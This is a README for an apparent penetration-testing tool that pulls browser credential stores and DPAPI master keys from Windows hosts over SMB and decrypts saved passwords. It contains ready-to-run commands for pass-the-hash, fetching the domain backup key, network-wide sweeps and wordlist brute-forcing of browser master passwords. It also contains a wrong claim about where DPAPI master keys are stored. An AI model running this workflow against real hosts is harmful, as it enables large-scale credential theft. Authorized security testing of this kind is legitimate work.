# BrowserDump

Offline browser credential extraction framework for authorized penetration testing. Downloads encrypted credential stores from Windows hosts via SMB, then decrypts passwords locally using DPAPI master keys (Chrome, Edge, Opera, Yandex) or Firefox NSS crypto.

**Python 3.10+** · **MIT License** · **Kali Linux**

## Overview

BrowserDump is a comprehensive toolkit for extracting and decrypting saved passwords from major Windows browsers during authorized penetration tests. The framework supports both online credential extraction via SMB and offline decryption workflows, with support for modern encryption schemes including Chrome v20 app-bound encryption.

**Target audience:** Red teamers, penetration testers, and security researchers conducting authorized assessments of Windows environments.

**What it solves:** Browser credentials are often the highest-value loot in post-exploitation scenarios. BrowserDump automates the entire pipeline from SMB enumeration through offline decryption, eliminating manual steps and supporting the most current encryption methods.

**Supported browsers:**
- Google Chrome (v10, v11, v20 app-bound)
- Microsoft Edge (v10, v11, v20)
- Opera (v10, v11)
- Yandex Browser (with and without master password)
- Mozilla Firefox (3DES and AES-256 with Primary Password support)

## Features

- **Full SMB pipeline** — Enumerate Windows users, download encrypted credential stores
- **Multi-browser support** — Chrome, Edge, Opera, Yandex, Firefox in one tool
- **v20 app-bound encryption** — Chrome 127+ support via SYSTEM DPAPI + CNG keys
- **Master key extraction** — Download raw DPAPI keys via SMB, decrypt with user password or DC backup key
- **Domain backup key integration** — Fetch from DC via LSARPC, decrypt ALL users' keys at once
- **Batch decryption** — Extract passwords from multiple browsers/users simultaneously
- **Firefox Primary Password detection** — Identifies locked browsers, suggests bruteforce commands
- **Yandex master password detection** — Detects sealed keys, enables targeted bruteforce
- **Browser history extraction** — Retrieve and analyze browsing patterns
- **Credential intelligence** — Detects password reuse, weak passwords, admin panels, internal resources, lateral movement pairs
- **HTML reporting** — Professional reports with findings, statistics, and credential tables
- **Session resumption** — Interrupt and resume multi-host engagements
- **Network scope support** — CIDR blocks with pre-scan (socket, nmap, masscan)
- **OPSEC modes** — Stealth delays, credential caching, minimal logging

## Installation

### Prerequisites

- **Python 3.10 or later**
- **Kali Linux** (recommended; other Linux distributions work with manual setup)
- **SMB/CIFS access** to target Windows hosts (port 445)

### Dependencies

```bash
pip install impacket pycryptodome pycryptodomex dpapick3 pyasn1
```

Or install via Poetry:

```bash
cd BrowserDump
poetry install
```

### Install via pip

```bash
pip install -e .
```

### Install via Poetry

```bash
poetry install
browserdump --help
```

## Quick Start

The simplest workflow: point BrowserDump at a host with credentials and get an HTML report.

```bash
browserdump run 192.168.1.50 -u admin -p 'AdminPass123' -o report.html
```

This single command:
1. Connects via SMB to enumerate users and browsers
2. Downloads encrypted credential stores
3. Extracts DPAPI master keys using the provided password
4. Decrypts all Chromium browsers and Firefox
5. Generates an HTML report with findings

## Usage

### Full Pipeline (`run`)

The `run` command executes the complete extraction workflow.

#### Single Host

```bash
browserdump run 192.168.1.50 -u admin -p 'Pass123' -o report.html
```

#### Multiple Hosts from File

```bash
browserdump run --targets hosts.txt -u admin -p 'Pass123' -o report.html
```

File format (`hosts.txt`):
```
192.168.1.50
192.168.1.51
192.168.1.52
```

#### CIDR Network Range

```bash
browserdump run --scope 192.168.1.0/24 -u admin -p 'Pass123' -o report.html
```

Pre-scans the entire /24 network for port 445, then processes alive hosts.

#### With Domain Backup Key (DC Method)

```bash
browserdump run --scope 192.168.0.0/24 -u admin -p 'Pass123' \
  -d contoso.local --dc 192.168.0.3 \
  -o report.html
```

Fetches the DPAPI backup key from the domain controller via LSARPC, enabling decryption of ALL users' master keys (not just the authenticated user).

#### With Existing PVK File

```bash
browserdump run 192.168.1.50 -u admin -p 'Pass123' \
  --pvk /path/to/backupkey.pvk \
  -o report.html
```

Uses a previously exported domain backup key (e.g., from `impacket-dpapi backupkeys --export`).

#### Resume Interrupted Session

```bash
browserdump run --targets hosts.txt -u admin -p 'Pass123' --session ./engagement_01/
# Ctrl+C after 5 hosts...

# Later, resume from where it stopped:
browserdump run --resume ./engagement_01/
```

Session data is stored in `engagement_01/session.json`, allowing recovery of completed work.

#### Stealth Mode (OPSEC)

```bash
browserdump run --targets hosts.txt -u admin -p 'Pass123' --stealth -o report.html
```

Adds 2-second delays between hosts, reduces output verbosity, minimizes SMB operations.

#### Skip Download (Enumeration Only)

```bash
browserdump run 192.168.1.50 -u admin -p 'Pass123' --no-download
```

Checks which users have browsers installed without downloading any files (useful for scoping and ACL verification).

### Subcommands

#### `collect` — Download Browser Blobs

```bash
browserdump collect 192.168.1.50 -u admin -p 'Pass123' --download ./blobs_50/
```

Connects via SMB and downloads credential files for all browsers. Automatically enumerates user profiles under `C:\Users\`.

**Options:**
- `--download DIR` — Output directory for downloaded files
- `--history` — Also download browser history (History, History-journal, etc.)
- `--history-only` — Download only history, skip credential stores
- `--no-pass` — Null authentication (for relay/guest scenarios)
- `-H LMHASH:NTHASH` — Pass-the-hash authentication

#### `keys` — Extract DPAPI Master Keys

```bash
browserdump keys -e /path/to/usermasterkeys_export -p 'UserPassword' -o masterkeys.mkf
```

Decrypts raw DPAPI master key files from a dploot export directory.

**Input methods:**
- `-p PASSWORD` — User's Windows password
- `--nthash HEX` — User's NTLM hash (LM:NT format)
- `--pvk FILE` — Domain backup key (.pvk file)
- `--dpapi-system HEX` — Raw DPAPI_SYSTEM hex (for SYSTEM keys)
- `--system HIVE --security HIVE` — Offline HIVE files

**Output:**
- `-o FILE` — Save to file (default: stdout, format: `{GUID}:HEX_KEY` per line)

#### `extract` — Decrypt Passwords from Browser

```bash
browserdump extract --browser chrome -b ./blobs_50/admin -m masterkeys.mkf -o creds.json
```

Decrypts passwords from a specific browser given decrypted master keys.

**Supported browsers:**
- `--browser chrome|edge|opera|yandex|firefox`

**Chrome v20 (app-bound):**
```bash
browserdump extract --browser chrome -b ./blobs_50/admin -m masterkeys.mkf \
  --system-mk system_masterkeys.mkf --cng-key ./blobs_50/systemkeys/
```

**Output formats:**
- `-f json` — JSON (default for credentials)
- `-f table` — Human-readable table
- `-f tsv` — Tab-separated values (for Excel)

#### `history` — Browser History Analysis

```bash
browserdump history -p ./blobs_50/admin
```

Displays browser history from downloaded credential databases.

**Options:**
- `--urls` — Show only URLs (one per line)
- `--internal` — Filter for internal resources (.local, .corp, 10.0.0.0/8, etc.)
- `--review` — Detailed view with visit counts and timestamps
- `--domain DOMAIN` — Filter by domain

Example:
```bash
browserdump history -p ./blobs_50/admin --internal --urls
```

#### `firefox-brute` — Firefox Primary Password Bruteforce

```bash
browserdump firefox-brute -d /path/to/firefox/profile -w /path/to/wordlist.txt
```

Bruteforces Firefox Primary Password (if set) using a wordlist.

**Modes:**
- `-d PROFILE` — Offline mode (requires key4.db + logins.json)
- `HOST -u USER -p PASS` — SMB mode (direct connection to host)

#### `yandex-brute` — Yandex Master Password Bruteforce

```bash
browserdump yandex-brute -d /path/to/Ya\ Passman\ Data --wordlist wordlist.txt
```

Bruteforces Yandex master password using sealed_key + PBKDF2.

#### `batch` — Batch Decrypt All Chromium Browsers

```bash
browserdump batch -b ./blobs_50 -m masterkeys.mkf -o credentials.json
```

Decrypts Chrome, Edge, Opera, and Yandex in one command.

## Output Structure

BrowserDump creates an organized session directory with all artifacts:

```
bd_192.168.1.50_2026-04-07_0932/
├── report.html                    ← Final HTML report (findings + credentials)
├── credentials.json               ← All decrypted credentials (JSON)
├── session.json                   ← Session state (for --resume)
├── backupkey.pvk                  ← Domain backup key (if --dc/--pvk used)
│
└── 192.168.1.50/                  ← Per-host directory
    ├── masterkeys.mkf             ← User DPAPI master keys (decrypted)
    ├── system_masterkeys.mkf      ← System DPAPI keys (v20 only)
    │
    └── blobs/                     ← Downloaded encrypted files
        ├── admin/
        │   ├── chrome/
        │   │   ├── Local State
        │   │   ├── Login Data
        │   │   └── Default/
        │   ├── edge/
        │   │   ├── Local State
        │   │   └── Login Data
        │   ├── yandex/
        │   │   ├── Local State
        │   │   └── Ya Passman Data
        │   └── mozila_firefox/
        │       └── <profile>/
        │           ├── key4.db
        │           └── logins.json
        │
        └── systemkeys/            ← CNG SystemKeys (Chrome v20)
            ├── {GUID}.key
            └── {GUID}.key
```

## HTML Report

The generated HTML report includes:

### Executive Summary
- Total credentials found
- Decryption success rate
- Number of hosts and users processed

### Overview Cards
- **Credential Statistics** — Total, decrypted, encrypted by browser
- **Browsers** — Chrome, Edge, Opera, Yandex, Firefox counts
- **Users** — Unique users across all hosts

### Attention Required Section
- **Password Reuse** — Identical passwords across multiple sites (CRITICAL)
- **Weak Passwords** — Passwords matching common patterns (HIGH)
- **Admin Panels** — Credentials for /admin, /wp-admin, /phpmyadmin, etc. (CRITICAL)
- **Lateral Movement** — Credentials for internal resources and ready-made pairs (HIGH)
- **Master Passwords** — Locked Yandex and Firefox browsers with suggested bruteforce commands

### Credentials Table
- **URL** — Website/application
- **Username** — Extracted username
- **Password** — Decrypted password (with copy button)
- **Browser** — Source (Chrome, Edge, Firefox, etc.)
- **User** — Windows username
- **Host** — Target IP address

Interactive features:
- **Search** — Filter by URL, username, or host
- **Copy to Clipboard** — One-click password copying
- **Sort** — Click column headers to sort
- **Severity Indicators** — Visual tags for reused, weak, or admin credentials

## Architecture

BrowserDump is organized into modular components:

```
BrowserDump/
├── browserdump/              ← Unified CLI package
│   ├── cli.py                ← Entry point (argparse + subcommands)
│   ├── batch.py              ← Batch decryption orchestrator
│   ├── masterkeys.py         ← Master key download/convert wrapper
│   └── history.py            ← History extraction wrapper
│
├── lib/                       ← Shared cryptography library
│   ├── dpapi.py              ← DPAPI utilities (master keys, blob decryption)
│   ├── nss.py                ← Firefox NSS crypto (3DES, AES-256, PBE)
│   ├── output.py             ← Output formatters (JSON, table, HTML)
│   └── analysis.py           ← Credential intelligence (reuse, weak passwords, etc.)
│
├── collect.py                ← SMB enumeration and download
├── modules/
│   ├── google/
│   │   └── chrome_extract.py ← Chrome decryption (uses lib/dpapi)
│   ├── edge/
│   │   └── edge_extract.py   ← Edge decryption
│   ├── opera/
│   │   └── opera_extract.py  ← Opera decryption
│   ├── yandex/
│   │   └── yandex_extract.py ← Yandex decryption
│   ├── firefox/
│   │   ├── firefox_extract.py ← Firefox offline decryption (uses lib/nss)
│   │   └── firefox_brute.py  ← Primary Password bruteforce
│   ├── masterkeys/
│   │   ├── mk_download.py    ← Download raw master keys via SMB
│   │   └── mk_convert.py     ← Decrypt master keys offline
│   ├── backup_key/
│   │   └── batch_extract.py  ← Legacy batch tool (subprocess-based)
│   └── history/
│       ├── history_show.py   ← Display browser history
│       └── history_review.py ← Classify history (internal/external)
│
└── pyproject.toml            ← Poetry configuration
```

## Encryption Schemes

BrowserDump handles two fundamentally different encryption approaches:

### Chromium Browsers (Chrome, Edge, Opera, Yandex)

**Encryption method:** Windows DPAPI (Data Protection API)

**Flow:**
1. Passwords encrypted with user's DPAPI master key
2. Master key stored encrypted in Windows registry under `HKEY_CURRENT_USER\Software\Microsoft\Vault`
3. Master key protected by user's password via PBKDF2 + AES

**Offline decryption requires:**
- Encrypted credential store (Login Data / Ya Passman Data)
- Decrypted DPAPI master key (in format: `{GUID}:HEX_KEY`)

**Master key sources:**
- User's Windows password (via PBKDF2 key derivation)
- NT hash (requires less computation than password)
- Domain backup key (.pvk file from DC)
- DPAPI_SYSTEM hash (from SECURITY hive, for system/service accounts)

**Chrome v20 (127+) special handling:**
- Uses app-bound encrypted key (additional AES wrapping)
- Requires SYSTEM DPAPI master key + CNG SystemKeys
- CNG keys automatically downloaded when v20 detected

### Firefox (NSS Crypto, Not DPAPI)

**Encryption method:** Network Security Services (NSS), independent of DPAPI

**Flow:**
1. Master password (if set) → PBKDF2 derives encryption key
2. key4.db contains encrypted key material
3. Passwords encrypted with derived key using 3DES (older) or AES-256 (Firefox 75+)

**Offline decryption requires:**
- key4.db (NSS database)
- logins.json (encrypted login entries)
- Primary Password (if set; empty string if unset)

**Special handling:**
- Empty Primary Password automatically attempted
- If password-locked, tool detects and suggests bruteforce
- Supports both 3DES (Firefox 58-74) and AES-256 (75+)
- Multiple nssPrivate entries handled automatically

## Master Password Detection

BrowserDump automatically detects when browsers require master passwords and provides recovery suggestions.

### Yandex Master Password

**Detection:** Checks `sealed_key` field in `active_keys` table in Ya Passman Data.

**If detected:**
```
WARNING: admin/yandex — master password set → use browserdump yandex-brute

[Attention Required]
→ admin/yandex: Use this command to bruteforce:
  browserdump yandex-brute -d "/path/to/Ya Passman Data" --wordlist wordlist.txt
```

**Bruteforce:**
```bash
browserdump yandex-brute -d "/path/to/Ya Passman Data" --wordlist /usr/share/wordlists/rockyou.txt
```

### Firefox Primary Password

**Detection:** Attempts to verify empty password against `password` metadata entry in key4.db.

**If detected:**
```
WARNING: admin/firefox — Primary Password set → use browserdump firefox-brute

[Attention Required]
🔒 admin/firefox (Primary Password):
  browserdump firefox-brute -d "/path/to/profile" --wordlist wordlist.txt
```

**Bruteforce:**
```bash
browserdump firefox-brute -d "/home/admin/.mozilla/firefox/profile.xyz" \
  --wordlist /usr/share/wordlists/rockyou.txt
```

## Dependencies

All dependencies specified in `pyproject.toml`:

| Package | Version | Purpose |
|---------|---------|---------|
| `impacket` | ≥ 0.10.0 | SMB connectivity, DPAPI utilities, RPC/LSARPC |
| `pycryptodome` | ≥ 3.18.0 | AES, 3DES, PBKDF2 primitives |
| `pycryptodomex` | ≥ 3.11.0 | Alternate cryptography library (Chrome v20) |
| `dpapick3` | ≥ 0.7.1 | DPAPI blob parsing and decryption |
| `pyasn1` | ≥ 0.4.8 | ASN.1 parsing for Firefox key4.db |

**Installation:**
```bash
pip install impacket pycryptodome pycryptodomex dpapick3 pyasn1
```

Standard library components used throughout:
- `sqlite3` — Read Login Data, key4.db, History databases
- `json` — Parse credentials, session files
- `socket` — Pre-scan port 445
- `subprocess` — Call standalone tools (collect.py, mk_convert.py)

## Common Scenarios

### Scenario 1: Single Host with Known User Password

```bash
browserdump run 192.168.1.100 -u john -p 'john_password_123' -o results.html
```

**What happens:**
1. SMB connect as john
2. Enumerate john's browsers
3. Download credential stores
4. Derive john's DPAPI master key from his password
5. Decrypt his saved passwords
6. Generate report

### Scenario 2: Network Range with Domain Credentials + Backup Key

```bash
browserdump run --scope 192.168.1.0/24 \
  -u admin -p 'AdminPass' -d company.local \
  --dc 192.168.1.10 \
  -o engagement_report.html
```

**What happens:**
1. Pre-scan /24 for port 445 (socket method, fast)
2. Fetch domain DPAPI backup key from DC (LSARPC)
3. For each alive host:
   - Download all users' encrypted credential stores
   - Download all users' raw DPAPI master key files
   - Decrypt ALL users' master keys (via backup key, not just admin)
   - Decrypt all users' passwords
4. Generate unified report with all findings

### Scenario 3: Already Downloaded Blobs — Offline Decryption

If you've already obtained encrypted blobs and master keys:

```bash
# You have:
# - ./blobs_192.168.1.50/ (downloaded via collect.py)
# - masterkeys.mkf (from mk_convert.py with password/pvk)

browserdump batch -b ./blobs_192.168.1.50 -m masterkeys.mkf -o creds.json -f json
```

### Scenario 4: Firefox Primary Password Bruteforce

```bash
# First, detect Firefox lock
browserdump run 192.168.1.50 -u admin -p 'Pass123'
# Output shows: 🔒 admin/firefox — Primary Password set

# Then bruteforce
browserdump firefox-brute \
  -d /path/to/profile \
  --wordlist /usr/share/wordlists/rockyou.txt
```

### Scenario 5: Resume Interrupted Engagement

```bash
# Start multi-host engagement
browserdump run --targets hosts.txt -u admin -p 'Pass' --session ./engagement/
# ... processes 10 hosts, then Ctrl+C

# Later, resume from host 11
browserdump run --resume ./engagement/
# Automatically skips hosts 1-10 (marked "done")
```

## Legal Disclaimer

**BrowserDump is designed for authorized penetration testing only.**

This tool must be used exclusively:
- On systems you own or have explicit written permission to test
- During authorized security assessments and penetration tests
- In compliance with all applicable laws and regulations
- With full knowledge and consent of the system owner

**Unauthorized access to computer systems is illegal.** The developers are not responsible for misuse of this tool. Ensure you have proper authorization before running BrowserDump against any target.

## Troubleshooting

### SMB Connection Fails
```
✗ SMB connect/auth failed
```

**Solutions:**
- Verify host is reachable: `ping 192.168.1.50`
- Check port 445: `nc -zv 192.168.1.50 445`
- Verify credentials: `net use \\192.168.1.50\c$ /u:admin password` (Windows) or `smbclient -U admin //192.168.1.50/c$` (Linux)
- Try pass-the-hash: `browserdump run 192.168.1.50 -u admin -H LM:NT -o report.html`

### No Browser Data Found
```
! No browser data found
```

**Possible causes:**
- Browsers never opened on target (no profiles created)
- Browsers use cloud sync (credentials stored remotely, not locally)
- User permissions prevent SMB access to AppData

**Verify:**
```bash
browserdump run 192.168.1.50 -u admin -p 'Pass' --no-download
```

Shows which users have browsers installed.

### Key Mismatch
```
✗ admin/chrome — key mismatch
```

**Cause:** Downloaded master keys don't match the encryption key used for this user's credentials.

**Solutions:**
1. Verify you have the right user's master key:
   ```bash
   browserdump keys -e /export/dir -p 'user_password' -o mk.mkf
   ```

2. If using backup key, ensure it's the DC's current key:
   ```bash
   browserdump run ... --dc 192.168.1.10 ...
   ```

3. For domain-joined systems, try different users' passwords

### Firefox Locked (Primary Password)

```
! admin/firefox — Primary Password set → use browserdump firefox-brute
```

Bruteforce the password:

```bash
browserdump firefox-brute -d /path/to/profile --wordlist wordlist.txt
```

Or attempt common passwords:

```bash
echo -e "password\n123456\nadmin\nP@ssw0rd" | \
  while read pw; do
    echo "Trying: $pw"
    browserdump firefox-brute -d /path/to/profile --password "$pw" && break
  done
```

### HTML Report Won't Open

If the generated HTML file is corrupted:

1. Check file size:
   ```bash
   ls -lh report.html
   ```

2. Try alternative format:
   ```bash
   browserdump batch -b blobs/ -m keys.mkf -f json -o creds.json
   ```

3. Verify credentials were extracted:
   ```bash
   cat creds.json
   ```

## Performance Tips

- **Pre-scan optimization** — Use socket scan for local networks, nmap for complex networks:
  ```bash
  browserdump run --scope 10.0.0.0/24 ... --nmap
  ```

- **Skip empty hosts** — BrowserDump automatically skips hosts with no browser data (quick SMB check first)

- **Parallel processing** — For multiple unrelated targets, run separate BrowserDump instances

- **Credential caching** — Session files cache results, use `--resume` to skip completed hosts

## Support & Feedback

For issues, questions, or contributions, please open an issue on the repository.

## License

MIT License — See LICENSE file for details.

---

**Stay ethical. Get authorized. Test responsibly.**
